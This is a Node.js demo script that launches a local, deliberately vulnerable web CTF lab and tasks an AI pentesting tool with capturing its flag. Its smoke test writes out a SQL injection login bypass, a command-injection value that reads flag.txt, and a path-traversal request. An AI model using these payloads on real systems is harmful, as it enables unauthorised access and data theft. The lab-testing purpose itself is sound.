#!/usr/bin/env node
/**
 * End-to-end demo for the local Web CTF fixture.
 *
 * Flow:
 *   1. Start fixtures/web-ctf-lab/server.mjs on a free port.
 *   2. Smoke-test the lab directly (robots -> SQLi login -> command injection
 *      -> path traversal) so a broken fixture is caught before the model runs.
 *   3. Create an AttackGraph task whose target is host.docker.internal:<port>,
 *      so the sandbox container can reach the host-side fixture.
 *   4. Poll the task until it reaches a terminal state and print the run
 *      directory and workspace URL.
 *
 * Usage:
 *   node scripts/demo-web-ctf.mjs --model deepseek/deepseek-flash
 *   npm run demo:web-ctf -- --model deepseek/deepseek-flash
 *
 * The model must use the same provider prefix as the global config
 * (~/.config/attackgraph/config.yaml / %APPDATA%\attackgraph\config.yaml).
 * The task uses the global sandbox image unless --image is supplied.
 */

import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";

const repoRoot = resolve(dirname(fileURLToPath(import.meta.url)), "..");
const labScript = join(repoRoot, "fixtures", "web-ctf-lab", "server.mjs");
const demoFlag = "POCTF{l4b_acceptance}";

const args = parseArgs(process.argv.slice(2));
const model = args.model ?? process.env.ATTACKGRAPH_DEMO_MODEL ?? "deepseek/deepseek-flash";
const serverUrl = (
  args.server ??
  process.env.ATTACKGRAPH_SERVER_URL ??
  "http://127.0.0.1:8787"
).replace(/\/+$/, "");
const autoStartServer = args["no-start-server"] !== true;
const waitForTask = args["no-wait"] !== true;
const keepAlive = args["keep-alive"] === true;
const smokeOnly = args["smoke-only"] === true;
const timeoutMinutes = Number(args["timeout-minutes"] ?? 20);
const timeoutMs =
  (Number.isFinite(timeoutMinutes) && timeoutMinutes > 0 ? timeoutMinutes : 20) * 60_000;
const image = typeof args.image === "string" ? args.image : undefined;

const children = new Set();
let tempDir;

function parseArgs(argv) {
  const parsed = {};
  for (let index = 0; index < argv.length; index += 1) {
    const token = argv[index];
    if (!token?.startsWith("--")) continue;
    const [key, inline] = token.slice(2).split("=", 2);
    if (inline !== undefined) {
      parsed[key] = inline;
    } else if (argv[index + 1] !== undefined && !argv[index + 1].startsWith("--")) {
      parsed[key] = argv[index + 1];
      index += 1;
    } else {
      parsed[key] = true;
    }
  }
  return parsed;
}

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function cleanup() {
  for (const child of children) {
    if (child.exitCode === null && child.signalCode === null) {
      child.kill("SIGTERM");
    }
  }
  children.clear();
}

process.on("SIGINT", () => {
  cleanup();
  process.exit(130);
});
process.on("exit", cleanup);

function spawnCommand(command, commandArgs, options = {}) {
  const { shell, ...rest } = options;
  const child = spawn(command, commandArgs, {
    cwd: repoRoot,
    stdio: ["ignore", "pipe", "pipe"],
    windowsHide: true,
    // npm global shims on Windows are .cmd files, so only those need cmd.exe.
    shell: shell ?? (process.platform === "win32" && command.toLowerCase().endsWith(".cmd")),
    ...rest,
  });
  children.add(child);
  child.once("exit", () => children.delete(child));
  return child;
}

function attackgraphCommand() {
  return (
    process.env.ATTACKGRAPH_BIN ??
    (process.platform === "win32" ? "attackgraph.cmd" : "attackgraph")
  );
}

async function waitForHealth(url, child, timeout = 30_000) {
  const deadline = Date.now() + timeout;
  let output = "";
  let spawnError;
  child?.stdout?.on("data", (chunk) => {
    output += chunk.toString("utf8");
  });
  child?.stderr?.on("data", (chunk) => {
    output += chunk.toString("utf8");
  });
  child?.once("error", (error) => {
    spawnError = error;
  });

  while (Date.now() < deadline) {
    if (spawnError !== undefined) {
      throw new Error(`无法启动 AttackGraph 服务：${spawnError.message}`);
    }
    if (child !== undefined && child.exitCode !== null) {
      throw new Error(`AttackGraph 服务启动失败：\n${output.trim()}`);
    }
    try {
      const response = await fetch(`${url}/api/health`, {
        signal: AbortSignal.timeout(1000),
      });
      if (response.ok) return;
    } catch {
      // Service is still booting.
    }
    await sleep(500);
  }
  throw new Error(`等待 AttackGraph 服务超时：${url}\n${output.trim()}`);
}

async function startLab() {
  const child = spawnCommand(process.execPath, [labScript], {
    env: {
      ...process.env,
      CTF_PORT: "0",
      // The sandbox container reaches the fixture through host.docker.internal.
      CTF_BIND: "0.0.0.0",
      CTF_FLAG: demoFlag,
    },
  });
  return await new Promise((resolve, reject) => {
    let output = "";
    const timer = setTimeout(() => reject(new Error("靶场启动超时")), 10_000);
    const onData = (chunk) => {
      output += chunk.toString("utf8");
      const match = output.match(/listening on (http:\/\/[^\s]+)/);
      if (match?.[1]) {
        clearTimeout(timer);
        resolve({ child, url: match[1] });
      }
    };
    child.stdout.on("data", onData);
    child.stderr.on("data", onData);
    child.once("error", (error) => {
      clearTimeout(timer);
      reject(error);
    });
    child.once("exit", (code) => {
      clearTimeout(timer);
      reject(new Error(`靶场提前退出（code=${code}）\n${output.trim()}`));
    });
  });
}

/** Cookie-aware fetch used only by the local smoke test, not by the sandbox. */
async function labRequest(jar, input) {
  let method = input.method ?? "GET";
  let url = input.url;
  let response;
  for (let redirects = 0; redirects <= 5; redirects += 1) {
    const headers = { ...(input.headers ?? {}) };
    if (jar.cookie) headers.cookie = jar.cookie;
    response = await fetch(url, {
      method,
      headers,
      ...(input.body === undefined || method === "GET" || method === "HEAD"
        ? {}
        : { body: input.body }),
      redirect: "manual",
    });
    const setCookie = response.headers.get("set-cookie");
    if (setCookie) jar.cookie = setCookie.split(";")[0] ?? "";
    const location = response.headers.get("location");
    if (response.status >= 300 && response.status < 400 && location) {
      url = new URL(location, url).toString();
      method = "GET";
      continue;
    }
    break;
  }
  if (!response) throw new Error("靶场请求失败");
  return { status: response.status, finalUrl: url, body: await response.text() };
}

async function smokeTest(labUrl) {
  const jar = { cookie: "" };
  const robots = await labRequest(jar, { url: `${labUrl}/robots.txt` });
  assert.match(robots.body, /\/admin/);
  assert.match(robots.body, /\/download/);

  const login = await labRequest(jar, {
    method: "POST",
    url: `${labUrl}/login`,
    headers: { "content-type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams({ username: "admin' OR '1'='1' -- ", password: "x" }).toString(),
  });
  assert.equal(login.status, 200);
  assert.equal(login.finalUrl, `${labUrl}/admin`);
  assert.match(login.body, /管理后台/);

  const ping = await labRequest(jar, {
    method: "POST",
    url: `${labUrl}/admin/ping`,
    headers: { "content-type": "application/x-www-form-urlencoded" },
    body: new URLSearchParams({ host: "127.0.0.1; cat flag.txt" }).toString(),
  });
  assert.match(ping.body, new RegExp(demoFlag.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")));

  const download = await labRequest(jar, {
    url: `${labUrl}/download?name=${encodeURIComponent("../flag.txt")}`,
  });
  assert.match(download.body, new RegExp(demoFlag.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")));

  console.log("[1/4] 靶场自检通过：robots → SQLi 登录 → 命令注入 → 路径穿越");
}

function taskConfigYaml(targetUrl) {
  const lines = [
    "version: 1",
    "task:",
    '  name: "web-ctf-lab-demo"',
    "  targets:",
    `    - ${JSON.stringify(targetUrl)}`,
    `  model: ${JSON.stringify(model)}`,
    "  description: |",
    "    本地 Web CTF 演示靶场。先读取 /robots.txt，再尝试登录、后台命令入口和下载接口。",
    "    这是授权测试目标，目标是取得 flag 并写入攻击图。",
    "  sandbox:",
    "    extra_hosts:",
    '      - "host.docker.internal:host-gateway"',
  ];
  if (image !== undefined) {
    lines.push(`    image: ${JSON.stringify(image)}`);
  }
  return `${lines.join("\n")}\n`;
}

async function createTask(targetUrl) {
  tempDir = await mkdtemp(join(tmpdir(), "attackgraph-web-ctf-demo-"));
  const configPath = join(tempDir, "attackgraph-task.yaml");
  await writeFile(configPath, taskConfigYaml(targetUrl), "utf8");

  const child = spawnCommand(attackgraphCommand(), [
    "task",
    "create",
    "--config",
    configPath,
    "--server",
    serverUrl,
    "--yes",
  ]);
  let stdout = "";
  let stderr = "";
  child.stdout.on("data", (chunk) => {
    stdout += chunk.toString("utf8");
  });
  child.stderr.on("data", (chunk) => {
    stderr += chunk.toString("utf8");
  });
  const code = await new Promise((resolve, reject) => {
    child.once("exit", resolve);
    child.once("error", reject);
  });
  if (code !== 0) {
    throw new Error(`创建任务失败（exit=${code}）：\n${stderr || stdout}`.trim());
  }
  const match = stdout.match(/任务已创建:\s*(\S+)/);
  if (!match?.[1]) throw new Error(`无法解析任务 ID：\n${stdout}`);
  console.log("[3/4] 任务已创建");
  console.log(stdout.trim());
  return match[1];
}

async function waitForTerminal(taskId) {
  const deadline = Date.now() + timeoutMs;
  let lastStatus = "";
  while (Date.now() < deadline) {
    const response = await fetch(`${serverUrl}/api/tasks/${encodeURIComponent(taskId)}`);
    if (!response.ok) throw new Error(`查询任务失败：HTTP ${response.status}`);
    const task = await response.json();
    if (task.status !== lastStatus) {
      lastStatus = task.status;
      console.log(`[4/4] 任务状态：${task.status}`);
    }
    if (task.status === "completed" || task.status === "cancelled") {
      return task;
    }
    await sleep(2000);
  }
  throw new Error(`等待任务结束超时（${timeoutMinutes} 分钟）`);
}

async function main() {
  console.log(`模型：${model}`);
  console.log(`服务：${serverUrl}`);

  const lab = await startLab();
  const labUrl = lab.url;
  const port = new URL(labUrl).port;
  const targetUrl = `http://host.docker.internal:${port}`;
  console.log(`[0/4] 靶场已启动：${labUrl}`);
  console.log(`      容器目标：${targetUrl}`);

  await smokeTest(labUrl);
  if (smokeOnly) {
    console.log("仅运行靶场自检，不创建 AttackGraph 任务。");
    return;
  }

  try {
    await waitForHealth(serverUrl);
  } catch (error) {
    if (!autoStartServer) throw error;
    console.log("[2/4] AttackGraph 未运行，尝试启动本地服务…");
    const port = new URL(serverUrl).port || "8787";
    const server = spawnCommand(attackgraphCommand(), ["--no-open", "--port", port]);
    await waitForHealth(serverUrl, server);
    console.log("[2/4] AttackGraph 服务已启动");
  }

  const taskId = await createTask(targetUrl);
  const taskUrl = `${serverUrl}/#/tasks/${encodeURIComponent(taskId)}`;
  console.log(`      工作台：${taskUrl}`);

  if (!waitForTask) {
    console.log("已跳过等待；靶场会保持运行，按 Ctrl+C 结束。");
    await new Promise(() => undefined);
  }

  const task = await waitForTerminal(taskId);
  console.log(`任务结束：${task.status}`);
  if (task.runDir) console.log(`运行目录：${task.runDir}`);
  console.log(`工作台：${taskUrl}`);

  // Optionally read the generated summary so the demo ends with a tangible result.
  if (task.runDir) {
    const summary = await readFile(join(task.runDir, "task_summary.md"), "utf8").catch(() => "");
    if (summary.trim()) {
      console.log("\n--- task_summary.md ---\n");
      console.log(summary.trim());
    }
  }

  if (keepAlive) {
    console.log("\n靶场和服务保持运行，按 Ctrl+C 结束。");
    await new Promise(() => undefined);
  }
}

main()
  .catch((error) => {
    console.error(`\n演示失败：${error instanceof Error ? error.message : String(error)}`);
    process.exitCode = 1;
  })
  .finally(async () => {
    cleanup();
    if (tempDir) await rm(tempDir, { recursive: true, force: true }).catch(() => undefined);
  });
